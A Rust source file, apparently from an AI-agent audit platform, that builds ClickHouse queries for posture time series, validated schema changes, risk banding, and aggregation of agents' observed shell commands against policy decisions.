                return Err(AgentumError::AuditQuery(format!(
                    "invalid project_id format: {p}"
                )));
            }
        }

        let now_unix = chrono::Utc::now().timestamp() as u64;
        let from_unix = now_unix.saturating_sub(window_secs);

        // Build the optional workspace / project predicates. Both are
        // `Nullable(String)` in the CH schema so we use `=` which handles
        // the NULL case correctly (a NULL row is simply excluded by the =
        // predicate — that's the correct behaviour for scope narrowing).
        let scope_clause = {
            let mut clauses = String::new();
            if let Some(ws) = workspace_id {
                clauses.push_str(&format!(" AND workspace_id = '{ws}'"));
            }
            if let Some(p) = project_id {
                clauses.push_str(&format!(" AND project_id = '{p}'"));
            }
            clauses
        };

        let sql = format!(
            "SELECT \
               toStartOfInterval(ts, INTERVAL {bucket_secs} SECOND) AS bucket, \
               {POSTURE_LANE_SELECT} \
             FROM audit_events \
             WHERE tenant_id = '{tenant_id}' \
               AND ts >= toDateTime({from_unix}) \
               AND ts <= toDateTime({now_unix}) \
               {scope_clause} \
               AND {CH_NOT_SIMULATION} \
             GROUP BY bucket \
             ORDER BY bucket ASC",
        );

        #[derive(clickhouse::Row, serde::Deserialize)]
        struct SeriesRow {
            /// Unix timestamp seconds of the bucket start.
            bucket: u32,
            deny: u64,
            masked: u64,
            anom: u64,
            hitl: u64,
            ok: u64,
        }

        let rows: Vec<SeriesRow> = self
            .client
            .query(&sql)
            .fetch_all::<SeriesRow>()
            .await
            .map_err(|e| AgentumError::AuditQuery(e.to_string()))?;

        let buckets: Vec<PostureSeriesBucket> = rows
            .into_iter()
            .map(|r| {
                let ts = chrono::DateTime::<chrono::Utc>::from_timestamp(r.bucket as i64, 0)
                    .map(|d| d.to_rfc3339())
                    .unwrap_or_default();
                PostureSeriesBucket {
                    ts,
                    deny: r.deny,
                    masked: r.masked,
                    anom: r.anom,
                    hitl: r.hitl,
                    ok: r.ok,
                }
            })
            .collect();

        Ok(buckets)
    }
}

// ---------------------------------------------------------------------------
// Schema-apply machinery + ScopeAuditQuery impl.
// ---------------------------------------------------------------------------

/// Report from [`ClickHouseAuditStore::apply_agent_schema`]: the list
/// of `dim_*` columns that were actually ADDed in this call. Empty when
/// every materialised dimension was already present with a matching
/// codec.
#[derive(Debug, Default, Clone, PartialEq, Eq)]
pub struct SchemaApplyReport {
    pub added: Vec<String>,
}

/// Errors surfaced by [`ClickHouseAuditStore::apply_agent_schema`].
/// Mapped into `AgentumError::Config` at the boundary so the
/// transactional install can render them as a 4xx response body.
#[derive(Debug, thiserror::Error)]
pub enum SchemaApplyError {
    #[error("invalid column name '{0}': must match ^dim_[a-z][a-z0-9_]{{0,31}}$")]
    InvalidColumn(String),
    #[error("unsupported codec '{0}'; allowed: String, LowCardinality(String), LowCardinality(Nullable(String)), Nullable(String)")]
    UnsupportedCodec(String),
    #[error(
        "codec conflict on column '{column}': existing={existing}, requested={requested}; \
         codec changes are not supported, retire the dimension first"
    )]
    CodecConflict {
        column: String,
        existing: String,
        requested: String,
    },
    #[error("audit: {0}")]
    Audit(String),
}

/// Column-name allow-list for `dim_*` audit columns. Total whitelist —
/// the regex permits only lowercase ascii letters / digits / underscores
/// after a `dim_` prefix, no quotes / semicolons / spaces possible.
/// Runs BEFORE every `format!`-interpolated DDL emit.
/// Quote a string literal for inlining into a ClickHouse SQL statement.
/// Used only for values that are already whitelist-validated upstream
/// (e.g. dim names that passed `validate_column_name`'s strict regex);
/// every other user-supplied value MUST go through a positional bind.
fn sql_quote_string(s: &str) -> String {
    let mut out = String::with_capacity(s.len() + 2);
    out.push('\'');
    for ch in s.chars() {
        match ch {
            '\'' => out.push_str("''"),
            '\\' => out.push_str("\\\\"),
            c => out.push(c),
        }
    }
    out.push('\'');
    out
}

fn validate_column_name(name: &str) -> Result<(), SchemaApplyError> {
    static RE: OnceLock<Regex> = OnceLock::new();
    let re = RE.get_or_init(|| {
        // The regex is a compile-time-valid static — the `.expect` is
        // sanctioned for `OnceLock`-backed statics.
        Regex::new(r"^dim_[a-z][a-z0-9_]{0,31}$").expect("static regex must compile")
    });
    if re.is_match(name) {
        Ok(())
    } else {
        Err(SchemaApplyError::InvalidColumn(name.to_string()))
    }
}

/// Allowed ClickHouse type expressions on declared `dim_*` columns.
/// Mirrors the parser's `ClickhouseHint::codec` default + the small
/// nullable variants. Anything else is hard-rejected here so unexpected
/// types (`Decimal`, `DateTime`, etc.) never reach a CH ALTER.
const ALLOWED_CODECS: &[&str] = &[
    "String",
    "LowCardinality(String)",
    "LowCardinality(Nullable(String))",
    "Nullable(String)",
];

fn validate_codec(codec: &str) -> Result<(), SchemaApplyError> {
    if ALLOWED_CODECS.contains(&codec) {
        Ok(())
    } else {
        Err(SchemaApplyError::UnsupportedCodec(codec.to_string()))
    }
}

/// Indirection over the two CH round-trips that
/// [`ClickHouseAuditStore::apply_agent_schema`] needs. Factored out so
/// unit tests can drive the loop with an in-memory fake (no
/// ClickHouse). Module-private; not part of the public surface.
#[async_trait]
trait SchemaApplyBackend: Send + Sync {
    /// Probe `system.columns` — `Ok(None)` ⇒ column does not exist.
    async fn column_type(&self, column: &str) -> Result<Option<String>, AgentumError>;
    /// Probe `system.columns.default_kind` — one of `''`, `'DEFAULT'`,
    /// `'MATERIALIZED'`, `'ALIAS'`. Used to
    /// detect when a column already carries the MATERIALIZED expression
    /// so a redundant idempotent `MODIFY COLUMN` is skipped at boot.
    /// Returns `Ok(None)` if the column does not exist.
    async fn column_default_kind(&self, column: &str) -> Result<Option<String>, AgentumError>;
    /// Issue an `ALTER TABLE ... ADD COLUMN IF NOT EXISTS` against
    /// ClickHouse.
    async fn exec_alter(&self, sql: &str) -> Result<(), AgentumError>;
}

#[async_trait]
impl SchemaApplyBackend for ClickHouseAuditStore {
    async fn column_type(&self, column: &str) -> Result<Option<String>, AgentumError> {
        ClickHouseAuditStore::column_type(self, column).await
    }
    async fn column_default_kind(&self, column: &str) -> Result<Option<String>, AgentumError> {
        ClickHouseAuditStore::column_default_kind(self, column).await
    }
    async fn exec_alter(&self, sql: &str) -> Result<(), AgentumError> {
        ClickHouseAuditStore::exec_alter(self, sql).await
    }
}

/// Pure schema-apply loop. See [`ClickHouseAuditStore::apply_agent_schema`]
/// for the public-surface contract.
async fn apply_agent_schema_inner<B: SchemaApplyBackend + ?Sized>(
    backend: &B,
    schema: &AgentSchema,
) -> Result<SchemaApplyReport, SchemaApplyError> {
    let mut added = Vec::new();
    for dim in &schema.dimensions {
        let Some(hint) = &dim.clickhouse else {
            continue;
        };
        if !hint.materialized {
            continue;
        }
        validate_column_name(&hint.column)?;
        validate_codec(&hint.codec)?;

        // `dim_<name>` columns are MATERIALIZED from the canonical
        // `dim_overflow` Map. The audit writer only ever populates
        // `dim_overflow`; without the MATERIALIZED expression the
        // dim columns stay empty and direct `WHERE dim_x = ...` reads
        // return zero rows. `dim.name` is regex-validated by
        // `rule_2_dimension_names` (`^[a-z][a-z0-9_]{0,31}$`) so the
        // SQL-quoted literal cannot break out of the string context.
        let dim_lit = sql_quote_string(dim.name.as_str());
        let materialized_expr = format!("MATERIALIZED dim_overflow[{dim_lit}]");

        if let Some(existing) = backend
            .column_type(&hint.column)
            .await
            .map_err(|e| SchemaApplyError::Audit(e.to_string()))?
        {
            if existing != hint.codec {
                return Err(SchemaApplyError::CodecConflict {
                    column: hint.column.clone(),
                    existing,
                    requested: hint.codec.clone(),
                });
            }
            // Skip the MODIFY when the column already
            // carries the MATERIALIZED expression. Without this probe
            // every API boot re-issues `MODIFY COLUMN ... MATERIALIZED`
            // for every dim of every tenant; CH treats it as a metadata
            // no-op but the round-trips compound at scale. The probe
            // tolerates a `None` from older CH versions (treats as
            // "needs MODIFY"), preserving the upgrade behaviour
            // for older columns with `DEFAULT ''`.
            let default_kind = backend
                .column_default_kind(&hint.column)
                .await
                .map_err(|e| SchemaApplyError::Audit(e.to_string()))?;
            if default_kind.as_deref() == Some("MATERIALIZED") {
                continue;
            }

            // Existing column lacking the MATERIALIZED expression
            // (older install with `DEFAULT ''`, or a CH version
            // that doesn't surface `default_kind`). Re-issue MODIFY
            // COLUMN to upgrade. Historical rows already on disk are
            // NOT recomputed — that requires a backfill;
            // new inserts populate correctly from this point on. Not
            // added to the SSE `added_columns` payload — the column
            // already existed.
            backend
                .exec_alter(&format!(
                    "ALTER TABLE audit_events MODIFY COLUMN {} {} {}",
                    hint.column, hint.codec, materialized_expr
                ))
                .await
                .map_err(|e| SchemaApplyError::Audit(e.to_string()))?;
            continue;
        }

        // `hint.column` and `hint.codec` are both whitelist-validated
        // immediately above; `dim.name` flows through `sql_quote_string`
        // after passing the dim-name regex. The format!-interpolated
        // SQL is safe.
        backend
            .exec_alter(&format!(
                "ALTER TABLE audit_events ADD COLUMN IF NOT EXISTS {} {} {}",
                hint.column, hint.codec, materialized_expr
            ))
            .await
            .map_err(|e| SchemaApplyError::Audit(e.to_string()))?;
        added.push(hint.column.clone());
    }
    Ok(SchemaApplyReport { added })
}

#[async_trait]
impl ScopeAuditQuery for ClickHouseAuditStore {
    async fn distinct_scope_values(
        &self,
        tenant_id: Uuid,
        column: &str,
        within: Duration,
    ) -> Result<Vec<(String, DateTime<Utc>, i64)>, ScopeAuditQueryError> {
        // Re-validate the column name at the trust boundary — the
        // populator caller is in-process today, but the rule is "every
        // format!-interpolated SQL emits validates first."
        if validate_column_name(column).is_err() {
            return Err(ScopeAuditQueryError::InvalidColumn(column.to_string()));
        }
        let seconds = within.as_secs();
        // Read from the canonical `dim_overflow` Map
        // column, falling back to the `dim_<name>` column. Those
        // columns are MATERIALIZED from `dim_overflow` so either
        // source produces the same value for new rows; the coalesce is
        // retained to read historical rows installed earlier (when
        // the column was `DEFAULT ''` and never populated) until the
        // backfill runs.
        //
        // `column` is whitelist-validated as `dim_<name>` so the strip is
        // safe; `seconds` is a u64 literal. `tenant_id` binds positionally.
        let dim_name = column.strip_prefix("dim_").unwrap_or(column);
        // `coalesce` over `nullIf` would produce `Nullable(String)`; the
        // `clickhouse` 0.11 client cannot deserialise a Nullable column into
        // a plain `String`. Use `if(... != '', ..., '')` semantics inline
        // and filter the empty group out with HAVING.
        let sql = format!(
            "SELECT \
               if(dim_overflow[{dim_lit}] != '', \
                  dim_overflow[{dim_lit}], \
                  {col}) AS scope_value, \
               max(ts) AS last_seen, \
               toInt64(count()) AS event_count \
             FROM audit_events \
             WHERE tenant_id = ? AND ts > now() - INTERVAL {sec} SECOND \
             GROUP BY scope_value \
             HAVING scope_value != ''",
            col = column,
            dim_lit = sql_quote_string(dim_name),
            sec = seconds,
        );
        let rows = self
            .client
            .query(&sql)
            .bind(tenant_id.to_string())
            .fetch_all::<(String, u32, i64)>()
            .await
            .map_err(|e| ScopeAuditQueryError::Backend(e.to_string()))?;
        // ClickHouse `DateTime` returns as Unix seconds (u32 — same wire
        // format as the audit_events `ts` column already in this file).
        let out = rows
            .into_iter()
            .filter_map(|(value, ts_secs, count)| {
                DateTime::<Utc>::from_timestamp(ts_secs as i64, 0).map(|dt| (value, dt, count))
            })
            .collect();
        Ok(out)
    }
}

// =============================================================================
// Task 1.2 — risk aggregate helper functions (pure, no network).
// These live at module level so they are testable independently of
// ClickHouseAuditStore and shared by the impl + test module.
// =============================================================================

/// Numeric ordering for `RiskBand` (higher = worse). Used for sort keys.
fn risk_band_ord(b: RiskBand) -> u8 {
    match b {
        RiskBand::Critical => 3,
        RiskBand::High => 2,
        RiskBand::Medium => 1,
        RiskBand::Ok => 0,
    }
}

/// Reduce a `RiskSignalCounts` to a `RiskBand` by worst-band-wins across
/// the signal axes (Shield health, alert firings, anomaly events, HITL wait).
///
/// Mapping (worst-band-wins):
/// - Critical if `shield_broken > 0 || alerts_critical > 0`
/// - High if `alerts_high > 0 || anomaly_new_capability > 0 || hitl_waiting_long > 0`
/// - Medium if `shield_quiet > 0`
/// - Ok otherwise
fn band_from_risk_counts(c: &RiskSignalCounts) -> RiskBand {
    if c.shield_broken > 0 || c.alerts_critical > 0 {
        RiskBand::Critical
    } else if c.alerts_high > 0 || c.anomaly_new_capability > 0 || c.hitl_waiting_long > 0 {
        RiskBand::High
    } else if c.shield_quiet > 0 {
        RiskBand::Medium
    } else {
        RiskBand::Ok
    }
}

/// Derives a `health_state` column value from an `EndpointAuditRow`.
///
/// Returns one of `""` (no signal), `"shield_broken"`, `"host_offline"`,
/// `"shield_quiet"`. Inspects the JSON payload of `kind = "shield_state"`
/// rows; all other kinds return `""`.
///
/// The `ShieldState` payload shape is `{ tier, attached, detail }` (see
/// `crates/agentum-audit/src/endpoint/event.rs::EventKind::ShieldState`).
/// Convention (mirrors the endpoint-plane risk-rollup design §4.2):
///   - `attached = false`        → `shield_broken`
///   - `tier == "host_offline"`  → `host_offline`
///   - `tier == "quiet"`         → `shield_quiet`
///   - anything else             → `""`
fn health_state_for_row(row: &EndpointAuditRow) -> &'static str {
    if row.kind != "shield_state" {
        return "";
    }
    let v: serde_json::Value = match serde_json::from_str(&row.payload) {
        Ok(v) => v,
        Err(_) => return "",
    };
    let attached = v.get("attached").and_then(|x| x.as_bool()).unwrap_or(true);
    if !attached {
        return "shield_broken";
    }
    match v.get("tier").and_then(|x| x.as_str()) {
        Some("host_offline") => "host_offline",
        Some("quiet") => "shield_quiet",
        _ => "",
    }
}

/// Sum all children's signal counts into one aggregate `RiskSignalCounts`.
fn risk_sum_counts(children: &[RiskChildAgg]) -> RiskSignalCounts {
    children
        .iter()
        .fold(RiskSignalCounts::default(), |acc, c| RiskSignalCounts {
            shield_broken: acc.shield_broken.saturating_add(c.signals.shield_broken),
            shield_quiet: acc.shield_quiet.saturating_add(c.signals.shield_quiet),
            alerts_critical: acc
                .alerts_critical
                .saturating_add(c.signals.alerts_critical),
            alerts_high: acc.alerts_high.saturating_add(c.signals.alerts_high),
            anomaly_new_capability: acc
                .anomaly_new_capability
                .saturating_add(c.signals.anomaly_new_capability),
            hitl_waiting_long: acc
                .hitl_waiting_long
                .saturating_add(c.signals.hitl_waiting_long),
        })
}

// =============================================================================
// R07-C — Endpoint audit durability
//
// Adds a separate `endpoint_audit_events` table populated from the
// `/api/v1/logs` ingest path. The table mirrors the wire shape of
// `agentum_audit::endpoint::AuditEvent` and supports a per-tier TTL
// (free 30 d, paid/enterprise 365 d). The in-memory ring on the route
// remains the hot cache; ClickHouse is the durable fallback consulted
// when the requested window predates the ring's coverage.
//
// `body_redacted` is intentionally Nullable + ZSTD-compressed; raw body
// retention is deferred. Do NOT add a `body_raw` column here.
// =============================================================================

/// Filter used by [`EndpointDurableStore::query_endpoint_events`] when serving
/// reads that fall outside the in-memory ring's coverage.
///
/// Added `workspace_id`, `project_id`, and `agent_ids` so the
/// endpoint-audit read handlers can apply project-scope filtering.
/// `#[derive(Default)]` keeps the existing literal construction sites
/// (`endpoint_logs.rs:977,:1268,:1685`) compile-clean — they continue to
/// set only the original 9 fields and the three new optionals default to
/// `None`. `DateTime::<Utc>::default()` returns UNIX_EPOCH and
/// `u32::default()` returns 0; callers always set `from`/`to`/`limit`
/// explicitly, so the defaults are never observed in practice.
/// EV-BE-ENDPOINT-ACTIVITY (Phase 4 Task 4.1) — filter shape for
/// [`AuditStore::query_endpoint_activity`].
///
/// Scoped to a single `(tenant_id, workspace_id, project_id)` triple — the
/// route layer resolves all three from the URL + operator identity before
/// constructing this filter. Each of the `*_in` lists uses the
/// "empty list = no filter" convention so the ClickHouse impl can build
/// one stable SQL shape regardless of which filters are set.
///
/// `device_id` is optional: `None` = project-scope (all devices in the
/// project). The Task 4.2 device-scope endpoint passes `Some(uuid)` through
/// without any other change.
#[derive(Debug, Clone)]
pub struct EndpointActivityFilter {
    /// Tenant UUID string (operator-resolved). The ClickHouse impl parses
    /// this to a `Uuid`; malformed input surfaces as `AuditQuery`.
    pub tenant_id: String,
    /// Workspace UUID string (URL path segment). Same parsing posture.
    pub workspace_id: String,
    /// Project UUID string (URL path segment). Same parsing posture.
    pub project_id: String,
    /// Optional device narrowing. `None` = project-wide (all devices in
    /// the project); `Some(uuid_str)` = single-device drawer. Task 4.2
    /// re-uses this method by setting this to `Some(_)`.
    pub device_id: Option<String>,
    /// SNI allow-list (case-sensitive). Empty/`None` = no SNI filter.
    pub sni_in: Option<Vec<String>>,
    /// Verdict allow-list (`"allow"` / `"deny"` / `"transform"`). Empty/
    /// `None` = no verdict filter.
    pub verdict_in: Option<Vec<String>>,
    /// `EventKind::type` allow-list (e.g. `"request_received"`,
    /// `"decision_emitted"`, `"tool_call_observed"`). Empty/`None` = no
    /// kind filter.
    pub kind_in: Option<Vec<String>>,
    /// Phase 4.5 Task 4.5.1 — restrict rows to this set of `event_id`s.
    /// Empty/`None` = no event_id filter. Used by the firing detail
    /// triage wall to pin the Activity panel to the firing's
    /// `contributing_event_ids`. Each entry must be a valid UUID string;
    /// the ClickHouse impl rejects malformed values with `AuditQuery`.
    /// Capped at 200 entries by the route layer.
    pub event_id_in: Option<Vec<String>>,
    /// Window lower bound. `None` = no lower bound (the route layer always
    /// fills this — the store-level default would otherwise scan the
    /// whole partition).
    pub from_ts: Option<DateTime<Utc>>,
    /// Window upper bound. `None` = no upper bound. Same caveat as `from_ts`.
    pub to_ts: Option<DateTime<Utc>>,
    /// Page size. Pre-clamped by the route to ≤ 200; the impl enforces the
    /// same cap as defence in depth.
    pub limit: u32,
}

/// EV-BE-ENDPOINT-ACTIVITY (Phase 4 Task 4.1) — one Activity drawer row.
///
/// The schema is a flattening of `EndpointAuditRow`'s typed columns plus
/// a curated set of fields lifted out of the JSON `payload` via
/// `JSONExtractString` / `JSONExtractUInt`. The route layer joins each row
/// against the firings reverse-lookup to populate a `firings: Vec<…>`
/// field on the wire (the audit store does NOT know about firings — that
/// concern lives at the route layer).
///
/// **Optional fields.** Most payload-derived fields are `Option<…>`
/// because the underlying `EventKind` variant may or may not carry them.
/// `JSONExtractString` returns `""` when the path is absent; the impl
/// converts empty strings to `None` so the wire shape is clean.
#[derive(Debug, Clone, serde::Deserialize, serde::Serialize)]
pub struct EndpointActivityRow {
    pub event_id: String,
    /// `occurred_at` (event ts in tenant's wall-clock).
    pub ts: DateTime<Utc>,
    pub device_id: Option<String>,
    /// `EventKind::type` discriminant string (e.g. `"decision_emitted"`).
    pub kind: String,
    pub sni: Option<String>,
    pub prompt_preview: Option<String>,
    /// One of `"allow"` / `"deny"` / `"transform"` when the event is a
    /// `decision_emitted`; `None` otherwise.
    pub verdict: Option<String>,
    pub process_path: Option<String>,
    pub process_pid: Option<u32>,
    pub process_uid: Option<u32>,
    pub tier: Option<String>,
    pub policy_hash: Option<String>,
    pub decision_source: Option<String>,
    /// Free-form JSON value parsed from the `advice` payload field. `None`
    /// when the field is absent or did not parse as JSON.
    pub advice: Option<serde_json::Value>,
}

// =============================================================================
// Task C (2026-10-07 endpoint observe/allow UX) — Observed shell commands.
//
// Aggregates the per-sub-action shell evaluations the endpoint plane records
// on `decision_emitted` events (Task B: `kind.detail.sub_actions[*]`,
// `kind.detail.command_redacted`, `kind.detail.unanalyzable_reason`) into one
// row per `(agent_id, action)`, plus a separate bucket per unanalyzable reason.
// Events emitted before Task B carry no `sub_actions` and contribute nothing.
// =============================================================================

/// Filter for [`AuditStore::query_observed_commands`]. Always scoped to a
/// `(tenant_id, workspace_id, project_id)` triple resolved by the route layer;
/// every query binds all three.
#[derive(Debug, Clone)]
pub struct ObservedCommandsFilter {
    /// Tenant UUID string (operator-resolved).
    pub tenant_id: String,
    /// Workspace UUID string (URL path segment).
    pub workspace_id: String,
    /// Project UUID string (URL path segment).
    pub project_id: String,
    /// Optional agent narrowing (UUID string).
    pub agent_id: Option<String>,
    /// Optional device narrowing (UUID string).
    pub device_id: Option<String>,
    /// Window lower bound (inclusive).
    pub from_ts: DateTime<Utc>,
    /// Window upper bound (inclusive).
    pub to_ts: DateTime<Utc>,
    /// Max rows per bucket (actions / unanalyzable). Capped at
    /// [`OBSERVED_COMMANDS_MAX_LIMIT`] by the store as defence in depth.
    pub limit: u32,
}

/// Hard cap on rows returned per bucket by
/// [`AuditStore::query_observed_commands`].
pub const OBSERVED_COMMANDS_MAX_LIMIT: u32 = 1000;

/// One observed Cedar action of a shell tool, aggregated over the window.
///
/// Counts are per evaluated sub-action occurrence (a command line running
/// `grep` twice counts twice):
/// - `allowed`: the sub-action's decision was `allow`.
/// - `denied`: decision `deny` on an event that was enforced
///   (`detail.would_block == false`).
/// - `would_block`: decision `deny` on an observe-mode event
///   (`detail.would_block == true`) — the call went through.
/// - `forbid`: decision `deny` with `forbid == true` — an explicit Cedar
///   `forbid`, a catalog hard-floor command, OR a structural PDP deny (no
///   policy installed, agent suspended/inactive, stale bundle, …). It is
///   "forbidden or structural", NOT proof of an explicit `forbid` statement.
///   Overlaps `denied` / `would_block`.
#[derive(Debug, Clone, PartialEq, Eq, serde::Serialize, serde::Deserialize)]
pub struct ObservedCommandRow {
    pub agent_id: String,
    /// `tool:<shell>` (base tool) or `tool:<shell>:<bin>[:<verb>]`.
    pub action: String,
    pub count: u64,
    pub last_seen: DateTime<Utc>,
    /// Most recent non-empty DLP-redacted command line containing this
    /// action. `None` when no event carried one.
    pub example_command_redacted: Option<String>,
    /// Most recent `detail.host` (the LLM SNI the PDP used as Cedar
    /// resource). `None` when absent.
    pub host: Option<String>,
    /// R01: the most recent Gate-2 v2 `facts` object recorded for this
    /// sub-action (the redacted audit projection of the Cedar context it was
    /// evaluated with). `None` for v1 rows (no facts) and when absent.
    pub example_facts: Option<serde_json::Value>,
    pub allowed: u64,
    pub denied: u64,
    pub would_block: u64,
    pub forbid: u64,
}

/// One unanalyzable-command bucket: shell calls the parser refused (Cedar
/// never consulted for the commands), grouped by `(agent_id, tool, reason)`.
#[derive(Debug, Clone, PartialEq, Eq, serde::Serialize, serde::Deserialize)]
pub struct UnanalyzableCommandRow {
    pub agent_id: String,
    /// `detail.tool_name` (e.g. `bash`).
    pub tool: String,
    /// `detail.unanalyzable_reason` (already DLP-redacted at the endpoint).
    pub reason: String,
    pub count: u64,
    pub last_seen: DateTime<Utc>,
    pub example_command_redacted: Option<String>,
}

/// Result of [`AuditStore::query_observed_commands`].
#[derive(Debug, Clone, Default, PartialEq, Eq, serde::Serialize, serde::Deserialize)]
pub struct ObservedCommands {
    /// Ordered `last_seen DESC, action ASC`.
    pub actions: Vec<ObservedCommandRow>,
    /// Ordered `last_seen DESC, reason ASC`.
    pub unanalyzable: Vec<UnanalyzableCommandRow>,
    /// `true` when either bucket hit the limit (more rows exist).
    pub truncated: bool,
}

/// Build the two observed-commands SQL statements (actions, unanalyzable).
/// Pure so the tenant/scope predicates are unit-testable without ClickHouse.
/// Bind order for BOTH statements: tenant, workspace, project, then agent
/// (iff `has_agent`), then device (iff `has_device`). `limit` is the per-
/// bucket row count to fetch (callers pass `limit + 1` to detect truncation).
fn observed_commands_sql(
    has_agent: bool,
    has_device: bool,
    from_micros: i64,
    to_micros: i64,
    limit: u64,
) -> (String, String) {
    let mut conds: Vec<String> = vec![
        "tenant_id = ?".to_string(),
        "workspace_id = ?".to_string(),
        "project_id = ?".to_string(),
        "kind = 'decision_emitted'".to_string(),
    ];
    if has_agent {
        conds.push("agent_id = ?".to_string());
    }
    if has_device {
        conds.push("device_id = ?".to_string());
    }
    conds.push(format!(
        "occurred_at >= fromUnixTimestamp64Micro({from_micros})"
    ));
    conds.push(format!(
        "occurred_at <= fromUnixTimestamp64Micro({to_micros})"
    ));
    let where_clause = conds.join(" AND ");

    // Payload is the endpoint `AuditEvent` JSON: `kind` is the tagged
    // `EventKind`, `kind.detail` the `ToolDecisionDetail`.
    let actions = format!(
        "SELECT \
            agent_id, \
            JSONExtractString(sub, 'action') AS action, \
            count() AS cnt, \
            toUnixTimestamp64Micro(max(occurred_at)) AS last_seen, \
            argMaxIf(cmd, occurred_at, cmd != '') AS example, \
            argMaxIf(host, occurred_at, host != '') AS last_host, \
            argMaxIf(JSONExtractRaw(sub, 'facts'), occurred_at, JSONHas(sub, 'facts')) AS example_facts, \
            countIf(JSONExtractString(sub, 'decision') = 'allow') AS allowed, \
            countIf(JSONExtractString(sub, 'decision') = 'deny' AND NOT wb) AS denied, \
            countIf(JSONExtractString(sub, 'decision') = 'deny' AND wb) AS would_block, \
            countIf(JSONExtractString(sub, 'decision') = 'deny' \
                    AND JSONExtractBool(sub, 'forbid')) AS forbid \
         FROM ( \
            SELECT \
                toString(agent_id) AS agent_id, \
                occurred_at, \
                JSONExtractArrayRaw(payload, 'kind', 'detail', 'sub_actions') AS subs, \
                JSONExtractString(payload, 'kind', 'detail', 'command_redacted') AS cmd, \
                JSONExtractString(payload, 'kind', 'detail', 'host') AS host, \
                JSONExtractBool(payload, 'kind', 'detail', 'would_block') AS wb \
            FROM endpoint_audit_events \
            WHERE {where_clause} \
         ) \
         ARRAY JOIN subs AS sub \
         GROUP BY agent_id, action \
         HAVING action != '' \
         ORDER BY last_seen DESC, action ASC, agent_id ASC \
         LIMIT {limit}"
    );

    let unanalyzable = format!(
        "SELECT \
            agent_id, \
            tool, \
            reason, \
            count() AS cnt, \
            toUnixTimestamp64Micro(max(occurred_at)) AS last_seen, \
            argMaxIf(cmd, occurred_at, cmd != '') AS example \
         FROM ( \
            SELECT \
                toString(agent_id) AS agent_id, \
                occurred_at, \
                JSONExtractString(payload, 'kind', 'detail', 'tool_name') AS tool, \
                arrayFilter(x -> x != '', arrayConcat( \
                    [JSONExtractString(payload, 'kind', 'detail', 'unanalyzable_reason')], \
                    JSONExtract(payload, 'kind', 'detail', 'unanalyzable_reasons', 'Array(String)') \
                )) AS reasons, \
                JSONExtractString(payload, 'kind', 'detail', 'command_redacted') AS cmd \
            FROM endpoint_audit_events \
            WHERE {where_clause} \
         ) \
         ARRAY JOIN reasons AS reason \
         GROUP BY agent_id, tool, reason \
         ORDER BY last_seen DESC, reason ASC, agent_id ASC \
         LIMIT {limit}"
    );
    (actions, unanalyzable)
}

/// U2 fix round 1 — a substring scan over `payload` / `body_redacted`
/// (operator `?q=` search, `?decision=`) is bounded by the same
/// `max_execution_time` guard the main audit feed search uses. Empty when no
/// substring predicate is present.
pub fn endpoint_substring_settings(filter: &EndpointEventFilter) -> String {
    if filter.payload_substr.is_some()
        || filter.body_substr.is_some()
        || filter.body_contains.is_some()
    {
        format!(" SETTINGS max_execution_time = {FEED_SEARCH_MAX_EXECUTION_SECS}")
    } else {
        String::new()
    }
}

#[derive(Debug, Clone, Default)]
pub struct EndpointEventFilter {
    /// `None` is reserved for cross-tenant reads — only SuperAdmin operators
    /// route here. Tenant-scoped callers always set `Some(_)`.
    pub tenant_id: Option<uuid::Uuid>,
    pub device_id: Option<uuid::Uuid>,
    pub agent_id: Option<uuid::Uuid>,
    /// Workspace allowlist projection. When `Some`, AND-ed as
    /// `workspace_id = ?`. Applied AFTER the tenant predicate so the
    /// MergeTree partition pruning is unaffected.
    pub workspace_id: Option<uuid::Uuid>,
    /// Project allowlist projection. When `Some`, AND-ed as
    /// `project_id = ?`. Same ordering discipline as `workspace_id`.
    pub project_id: Option<uuid::Uuid>,
    /// Per-agent allowlist (resolved from the operator's project
    /// grants via the 1:1 `uq_agents_project` invariant). When `Some` and
    /// non-empty, AND-ed as `agent_id IN (?, ?, …)`. The single-agent
    /// shortcut on `agent_id` takes precedence — if both are set, the
    /// WHERE-builder emits only the `agent_id = ?` predicate. `agents.agent_id`
    /// is TEXT (mig 001:2); the WHERE-builder parses each entry through
    /// `coerce_uuid_for_filter` so any non-UUID textual id is mapped to
    /// the same deterministic UUID the ingest path used, and the
    /// ClickHouse `UUID` column bind matches.
    pub agent_ids: Option<Vec<String>>,
    pub kind: Option<String>,
    /// R57 — endpoint severity narrowing. When `Some`, AND-ed as
    /// `severity = '<safe>'` inlined behind the same `ch_string_safe`
    /// guard `kind` uses (rejects `'` and `\`). The `severity` column is
    /// `LowCardinality(String)` so the equality predicate is cheap. Emitted
    /// in `build_endpoint_event_conditions` immediately AFTER `kind` and
    /// BEFORE the time predicates — see the bind-order contract on
    /// `query_endpoint_events`. Inlined (not a `?` bind) because it carries
    /// no positional placeholder, exactly like `kind`.
    pub severity: Option<String>,
    pub from: DateTime<Utc>,
    pub to: DateTime<Utc>,
    pub limit: u32,
    /// R57 — pagination offset for `LIMIT n OFFSET m`. `None`/negative
    /// defaults to 0. ClickHouse honours `OFFSET` against the existing
    /// `ORDER BY occurred_at DESC` so paging is deterministic within a
    /// fixed `(from, to)` window. Has no effect on `count_endpoint_events`
    /// (count never paginates).
    pub offset: Option<i64>,
    /// R25 Phase 4 — token-granular body search. When `Some`, the query
    /// adds `hasTokenCaseInsensitive(body_redacted, ?)`, pruned by the
    /// `bf_body_token` skip index. ALWAYS AND-ed AFTER `tenant_id` + time
    /// (+ optional `device_id`) so the skip index prunes granules within
    /// the tenant/time partition — never a global body scan.
    pub body_contains: Option<String>,
    /// Substring body search. When `Some`, the query adds
    /// `positionCaseInsensitive(body_redacted, ?) > 0`, pruned by the
    /// `bf_body_ngram` skip index. Same tenant/time-leading discipline.
    pub body_substr: Option<String>,
    /// R57 follow-up — substring search over the full `payload` JSON (NOT
    /// `body_redacted`). When `Some`, adds `positionCaseInsensitive(payload,
    /// ?) > 0`. Unlike `body_substr`/`body_contains` (which target the
    /// sparse, prompt-only `body_redacted` column), this targets the always-
    /// populated `payload` blob — required for filters that key on payload
    /// fields like `decision_emitted`'s `"decision":"deny"`. No skip index
    /// (full payload scan), so it MUST stay tenant- + time-leading like the
    /// body predicates; callers always pass a bounded `from`/`to` window.
    pub payload_substr: Option<String>,
    /// R57 follow-up (demo polish) — kinds to EXCLUDE (`kind NOT IN (...)`),
    /// e.g. `["endpoint_identity_unresolved"]` so the diagnostic
    /// identity-resolution events don't dominate the default audit view.
    /// Inlined behind `ch_string_safe` like `kind`; emits no positional `?`.
